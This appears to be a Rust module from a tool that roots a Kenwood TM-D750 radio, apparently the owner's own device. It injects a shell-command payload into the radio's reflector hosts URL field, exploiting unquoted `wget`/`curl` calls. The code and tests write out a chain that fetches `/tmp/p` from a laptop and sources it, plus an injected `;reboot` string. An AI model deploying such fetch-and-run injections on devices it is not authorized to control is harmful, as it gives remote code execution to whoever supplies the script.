//! The reflector hosts URL: the payload, and where the radio keeps the URL.
//!
//! The radio's panel program `ex5240-Head_main` passes the URL to `curl`
//! unquoted, and the `ircddbgatewayd` XLX host downloader builds
//! `wget -q -O <temp> <URL>` and runs it through `/bin/sh -c` with the URL
//! unquoted. The payload shell-quotes the probe URL, then puts a `;` after it,
//! so the shell runs the rest of the chain after the first fetch:
//!
//! ```text
//! '<probe-url>';wget -qO /tmp/p http://<laptop-ip>:<port>/p;. /tmp/p
//! ```
//!
//! A single quote in the probe URL is written as `'\''`.
//!
//! Each of the radio's six profiles has two of these URLs and a number that
//! selects one of them. The main unit gives the panel the selected URL of the
//! profile in use, and [`UrlSlot`] names it.

use std::fmt;
use std::net::Ipv4Addr;

use kenwood_tmd750::settings::Effect;
use kenwood_tmd750::{Change, Profile, Setting, Settings};
use serde::{Deserialize, Serialize};

use crate::error::{Error, Result};

/// The most bytes that the radio stores for a URL.
pub const URL_FIELD_LEN: usize = 96;

/// What a payload has between the probe URL and the address of the laptop.
const FETCH: &str = ";wget -qO /tmp/p http://";

/// What a payload has after that address.
const RUN: &str = "/p;. /tmp/p";

/// Whether a byte is printable ASCII, from space to tilde.
const fn is_printable_ascii(byte: u8) -> bool {
    byte >= b' ' && byte <= b'~'
}

/// Build the payload for the URL field.
///
/// `probe_url` is the first URL in the chain. `None` or an empty string uses
/// `http://<laptop_ip>:<port>/x`. The probe URL must start with `http://` or
/// `https://` so it cannot be read as an option by the radio's downloader.
/// It is shell-quoted with single quotes; a single quote in it is written as
/// `'\''`. The payload is at most [`URL_FIELD_LEN`] bytes of printable ASCII.
///
/// # Errors
///
/// Returns [`Error::Url`] when the probe URL does not start with `http://` or
/// `https://`, or when the payload is longer than [`URL_FIELD_LEN`] bytes or
/// contains a byte that is not printable ASCII.
pub fn build_payload(probe_url: Option<&str>, laptop_ip: Ipv4Addr, port: u16) -> Result<String> {
    let probe = probe_url
        .filter(|url| !url.is_empty())
        .map_or_else(|| format!("http://{laptop_ip}:{port}/x"), str::to_owned);
    if !has_web_scheme(&probe) {
        return Err(Error::Url(format!(
            "probe URL must start with http:// or https://: {probe}"
        )));
    }
    let probe = crate::ssh::shell_quote_always(&probe);
    let payload = format!("{probe}{FETCH}{laptop_ip}:{port}{RUN}");
    validate_payload(&payload)?;
    Ok(payload)
}

/// Whether a URL starts with `http://` or `https://`, ignoring ASCII case.
pub(crate) fn has_web_scheme(url: &str) -> bool {
    url.get(..7)
        .is_some_and(|prefix| prefix.eq_ignore_ascii_case("http://"))
        || url
            .get(..8)
            .is_some_and(|prefix| prefix.eq_ignore_ascii_case("https://"))
}

/// Whether a URL is a payload: it fetches `/p` from a laptop and runs it.
///
/// That is every one of [`build_payload`], of this run or another one, and one
/// that was typed by hand without quotes around the probe URL.
#[must_use]
pub fn is_payload(url: &str) -> bool {
    let laptop = url
        .rsplit_once(FETCH)
        .and_then(|(_probe, rest)| rest.strip_suffix(RUN));
    laptop.is_some_and(|laptop| {
        let is_of_address = |byte: u8| byte.is_ascii_alphanumeric() || b".-:".contains(&byte);
        !laptop.is_empty() && laptop.bytes().all(is_of_address)
    })
}

/// Whether the radio's shell runs a part of `url` as a command, or could.
///
/// The library stores such a text only with a permission, and
/// [`UrlSlot::change`] gives it to payloads alone.
pub(crate) fn runs_commands(url: &str) -> bool {
    let change = Setting::ReflectorHostsUrl.to(url);
    change.is_ok_and(|change| change.effect() == Some(Effect::RunsShellCommands))
}

/// The URL of a radio with factory settings. It counts as the original where only
/// a payload is known.
#[must_use]
pub fn factory_url() -> &'static str {
    let url = Setting::ReflectorHostsUrl.factory_default();
    url.unwrap_or_default()
}

/// One of the two reflector hosts URLs of a profile.
///
/// A state file has it as the name of the profile and the number of the URL:
///
/// ```
/// use kenwood_tmd750::Profile;
/// use tmd750_linux::url::UrlSlot;
///
/// let slot = UrlSlot::new(Profile::Pm1, 2)?;
/// assert_eq!(slot.to_string(), "reflector hosts URL 2 of PM1");
/// # Ok::<(), tmd750_linux::Error>(())
/// ```
#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
#[serde(try_from = "StoredSlot", into = "StoredSlot")]
pub struct UrlSlot {
    profile: Profile,
    number: u8,
}

impl UrlSlot {
    /// URL `number` of `profile`.
    ///
    /// # Errors
    ///
    /// Returns [`Error::Url`] for a number other than 1 and 2.
    pub fn new(profile: Profile, number: u8) -> Result<Self> {
        if matches!(number, 1 | 2) {
            Ok(Self { profile, number })
        } else {
            Err(Error::Url(format!(
                "{profile} has the reflector hosts URLs 1 and 2, but no {number}"
            )))
        }
    }

    /// The URL that the main unit gives to the panel.
    ///
    /// # Errors
    ///
    /// Returns [`Error::Url`] when the radio selects neither URL 1 nor URL 2.
    pub fn in_use(settings: &Settings) -> Result<Self> {
        let selected = settings.get(Setting::ReflectorHostsUrlSelect);
        let number = selected.as_str().parse().unwrap_or_default();
        Self::new(settings.active_profile(), number)
    }

    /// The setting that holds the URL.
    const fn setting(self) -> Setting {
        if self.number == 2 {
            Setting::ReflectorHostsUrl2
        } else {
            Setting::ReflectorHostsUrl
        }
    }

    /// The URL that the radio holds here.
    ///
    /// # Errors
    ///
    /// Returns [`Error::Url`] when it is no text that the radio could show.
    pub fn read(self, settings: &Settings) -> Result<String> {
        let url = settings.get_in(self.setting(), self.profile);
        if url.is_recognized() {
            Ok(url.as_str().to_owned())
        } else {
            Err(Error::Url(format!("the {self} is unreadable: {url}")))
        }
    }

    /// The change that stores `url` here.
    ///
    /// Only a payload may run shell commands. The library refuses to store any
    /// other URL that the radio's shell would run a part of.
    ///
    /// # Errors
    ///
    /// Returns [`Error::Value`] when the radio does not take it.
    pub fn change(self, url: &str) -> Result<Change> {
        let change = self.setting().to(url)?.in_profile(self.profile);
        Ok(if is_payload(url) {
            change.allow_shell_commands()
        } else {
            change
        })
    }
}

impl fmt::Display for UrlSlot {
    fn fmt(&self, formatter: &mut fmt::Formatter<'_>) -> fmt::Result {
        let Self { profile, number } = self;
        write!(formatter, "reflector hosts URL {number} of {profile}")
    }
}

/// A [`UrlSlot`] in a state file.
#[derive(Serialize, Deserialize)]
struct StoredSlot {
    profile: String,
    number: u8,
}

impl From<UrlSlot> for StoredSlot {
    fn from(slot: UrlSlot) -> Self {
        Self {
            profile: slot.profile.to_string(),
            number: slot.number,
        }
    }
}

impl TryFrom<StoredSlot> for UrlSlot {
    type Error = Error;

    fn try_from(stored: StoredSlot) -> Result<Self> {
        let profile = stored.profile.parse();
        let profile = profile.map_err(|_| {
            Error::Url(format!(
                "{:?} is not a profile of the radio",
                stored.profile
            ))
        })?;
        Self::new(profile, stored.number)
    }
}

/// Return the problem with a URL field text, or `None` when it fits.
pub(crate) fn field_problem(value: &str) -> Option<String> {
    if value.len() > URL_FIELD_LEN {
        return Some(format!(
            "is {} bytes, the URL field holds at most {URL_FIELD_LEN}",
            value.len()
        ));
    }
    if !value.bytes().all(is_printable_ascii) {
        return Some("contains a byte that is not printable ASCII".to_owned());
    }
    None
}

/// Check that a payload or field text fits the URL field.
fn validate_payload(payload: &str) -> Result<()> {
    if let Some(problem) = field_problem(payload) {
        return Err(Error::Url(format!("payload {problem}")));
    }
    Ok(())
}

#[cfg(test)]
mod tests {
    use super::*;

    const LAPTOP: Ipv4Addr = Ipv4Addr::new(198, 51, 100, 15);

    #[test]
    fn default_payload_has_the_expected_form() {
        let payload = build_payload(None, LAPTOP, 8000).unwrap();
        assert_eq!(
            payload,
            "'http://198.51.100.15:8000/x';wget -qO /tmp/p http://198.51.100.15:8000/p;. /tmp/p",
            "default payload"
        );
        assert!(payload.len() <= URL_FIELD_LEN, "payload fits the field");
        assert!(
            payload.bytes().all(is_printable_ascii),
            "payload is printable ASCII"
        );
    }

    #[test]
    fn empty_probe_url_uses_the_default() {
        let default = build_payload(None, LAPTOP, 8000).unwrap();
        let empty = build_payload(Some(""), LAPTOP, 8000).unwrap();
        assert_eq!(empty, default, "empty probe URL is the default");
    }

    #[test]
    fn custom_probe_url_is_quoted() {
        let payload = build_payload(Some("https://example.test/xlx"), LAPTOP, 1234).unwrap();
        assert_eq!(
            payload,
            "'https://example.test/xlx';wget -qO /tmp/p http://198.51.100.15:1234/p;. /tmp/p",
            "custom probe URL"
        );
    }

    #[test]
    fn probe_url_metacharacters_are_quoted() {
        let payload = build_payload(Some("https://example.test/a b&c"), LAPTOP, 8000).unwrap();
        assert_eq!(
            payload,
            "'https://example.test/a b&c';wget -qO /tmp/p http://198.51.100.15:8000/p;. /tmp/p",
            "spaces and ampersands stay inside the quotes"
        );
        let payload = build_payload(Some("https://example.test/it's"), LAPTOP, 8000).unwrap();
        assert_eq!(
            payload,
            "'https://example.test/it'\\''s';wget -qO /tmp/p http://198.51.100.15:8000/p;. /tmp/p",
            "apostrophes are escaped"
        );
    }

    #[test]
    fn probe_url_must_have_a_web_scheme() {
        for url in ["-O/tmp/x", "example.test/x", "ftp://example.test/x"] {
            let error = build_payload(Some(url), LAPTOP, 8000).unwrap_err();
            assert!(
                matches!(&error, Error::Url(_)),
                "probe URL without http or https is rejected: {url}: {error}"
            );
        }
        assert!(
            build_payload(Some("HTTP://example.test/x"), LAPTOP, 8000).is_ok(),
            "scheme comparison ignores case"
        );
    }

    #[test]
    fn payload_must_fit_and_be_printable() {
        let suffix = ";wget -qO /tmp/p http://198.51.100.15:8000/p;. /tmp/p";
        let room = URL_FIELD_LEN - suffix.len() - 2;
        let prefix = "http://";
        let probe = format!("{prefix}{}", "a".repeat(room - prefix.len()));
        let payload = build_payload(Some(&probe), LAPTOP, 8000).unwrap();
        assert_eq!(payload.len(), URL_FIELD_LEN, "exactly 96 bytes fits");
        let too_long = format!("{prefix}{}", "a".repeat(room - prefix.len() + 1));
        let error = build_payload(Some(&too_long), LAPTOP, 8000).unwrap_err();
        assert!(
            matches!(&error, Error::Url(_)),
            "97 bytes is rejected: {error}"
        );
        let error = build_payload(Some("http://example.test/\u{e9}"), LAPTOP, 8000).unwrap_err();
        assert!(
            matches!(&error, Error::Url(_)),
            "non-ASCII is rejected: {error}"
        );
        assert!(
            build_payload(Some("http://example.test/a b"), LAPTOP, 8000).is_ok(),
            "space is printable ASCII and accepted"
        );
    }

    #[test]
    fn every_payload_is_recognized_and_no_url_is() {
        for probe in [None, Some("https://example.test/it's"), Some("http://a/x")] {
            let payload = build_payload(probe, LAPTOP, 8000).unwrap();
            assert!(is_payload(&payload), "a payload: {payload}");
        }
        let factory = Setting::ReflectorHostsUrl.factory_default().unwrap();
        for url in [
            "",
            factory,
            "'https://example.test/hosts.txt?a=1&b=2'",
            "http://198.51.100.15:8000/p;. /tmp/p",
            "'http://a/x';wget -qO /tmp/p http:///p;. /tmp/p",
            "'http://a/x';wget -qO /tmp/p http://b/p;reboot;. /tmp/p",
        ] {
            assert!(!is_payload(url), "not a payload: {url:?}");
        }
    }

    #[test]
    fn the_payload_of_the_recovery_guide_is_recognized() {
        let guide = include_str!("../docs/recovery.md");
        let by_hand = guide.lines().map(str::trim);
        let by_hand: Vec<&str> = by_hand.filter(|line| line.contains(";wget ")).collect();
        assert_eq!(by_hand.len(), 1, "the guide has one payload: {by_hand:?}");
        assert!(is_payload(by_hand[0]), "recognized: {by_hand:?}");
        let change = Setting::ReflectorHostsUrl.to(by_hand[0]);
        assert!(change.is_ok(), "the radio takes it: {change:?}");
    }

    #[test]
    fn only_a_payload_may_run_commands() {
        let slot = UrlSlot::new(Profile::Pm1, 1).unwrap();
        let allowed = |url: &str| {
            let bare = Setting::ReflectorHostsUrl.to(url).unwrap();
            slot.change(url).unwrap() != bare.in_profile(Profile::Pm1)
        };
        let payload = build_payload(None, LAPTOP, 8000).unwrap();
        assert!(runs_commands(&payload), "a shell runs a part of a payload");
        assert!(allowed(&payload), "a payload is allowed");
        for url in [
            "'https://example.test/hosts.txt?a=1&b=2'",
            "http://example.test/x;reboot",
        ] {
            assert!(runs_commands(url), "needs the permission: {url}");
            assert!(!allowed(url), "does not get it: {url}");
        }
        assert!(!runs_commands(factory_url()), "a plain URL is one word");
        assert!(!allowed(factory_url()), "a plain URL needs no permission");
    }

    #[test]
    fn a_slot_is_stored_as_profile_and_number() {
        let slot = UrlSlot::new(Profile::PmOff, 2).unwrap();
        let json = serde_json::to_string(&slot).unwrap();
        assert_eq!(json, r#"{"profile":"PM Off","number":2}"#, "stored form");
        let read: UrlSlot = serde_json::from_str(&json).unwrap();
        assert_eq!(read, slot, "read back");
        for wrong in [
            r#"{"profile":"PM6","number":1}"#,
            r#"{"profile":"PM1","number":0}"#,
            r#"{"profile":"PM1","number":3}"#,
        ] {
            assert!(
                serde_json::from_str::<UrlSlot>(wrong).is_err(),
                "refused: {wrong}"
            );
        }
    }
}
